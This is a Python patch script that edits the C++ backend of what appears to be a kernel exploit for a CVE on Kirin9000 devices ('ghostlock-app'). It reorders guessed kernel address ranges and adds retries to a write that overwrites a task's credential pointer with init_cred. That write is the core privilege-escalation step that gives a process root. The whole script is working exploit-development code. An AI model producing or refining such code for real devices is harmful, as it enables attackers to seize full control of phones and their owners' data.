#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Proxy L5 v3: retry a candidate when its write fails to land (z2 showed three of
four high halves landing without effect while the fourth -- 0xffffff80 -- never
landed), and try 0xffffff80 first since the task slab sits low."""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

OLD_HIS = '''                    static const uintptr_t his[4] = {
                        0xffffff8200000000ULL, 0xffffff8300000000ULL,
                        0xffffff8000000000ULL, 0xffffff8100000000ULL};'''
NEW_HIS = '''                    static const uintptr_t his[4] = {
                        0xffffff8000000000ULL, 0xffffff8200000000ULL,
                        0xffffff8300000000ULL, 0xffffff8100000000ULL};'''
assert OLD_HIS in s
s = s.replace(OLD_HIS, NEW_HIS, 1)

OLD_W = '''                        const bool cred_ok2 = l5_write(
                            cand + ghostlock::profile::task_cred_off(),
                            session.addresses.data_alias(
                                session.addresses.init_cred_image_addr()),
                            "L5 proxy: cred=init_cred");
                        if (!cred_ok2) continue;'''
NEW_W = '''                        bool cred_ok2 = false;
                        for (uint32_t ta = 0; ta < 2 && !cred_ok2; ta++)
                            cred_ok2 = l5_write(
                                cand + ghostlock::profile::task_cred_off(),
                                session.addresses.data_alias(
                                    session.addresses.init_cred_image_addr()),
                                "L5 proxy: cred=init_cred");
                        if (!cred_ok2) {
                            pr_warning("L5 proxy: write missed for hi=0x%016zx\\n",
                                       static_cast<size_t>(his[k]));
                            continue;
                        }'''
assert OLD_W in s
s = s.replace(OLD_W, NEW_W, 1)

io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('proxy v3: retry missed candidates, 0xffffff80 first')
